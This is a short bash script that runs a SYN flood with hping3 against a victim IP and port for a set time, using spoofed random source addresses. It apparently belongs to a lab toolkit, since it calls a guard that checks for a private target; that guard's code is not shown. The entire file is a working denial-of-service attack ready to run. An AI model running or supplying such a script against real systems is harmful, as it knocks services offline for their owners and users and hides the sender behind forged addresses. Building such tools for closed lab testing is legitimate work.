#!/bin/bash
# SYN flood with hping3. Usage: ./synflood.sh <victim_ip> [port] [seconds]
source "$(dirname "$0")/_guard.sh"
VICTIM="${1:?usage: synflood.sh <victim_ip> [port] [seconds]}"
PORT="${2:-80}"; SECS="${3:-10}"
require_private_target "$VICTIM"
need_tool hping3 hping
echo "SYN-flooding $VICTIM:$PORT for ${SECS}s (spoofed random source)..."
sudo timeout "$SECS" hping3 -S --flood --rand-source -p "$PORT" "$VICTIM" || true
echo "done."
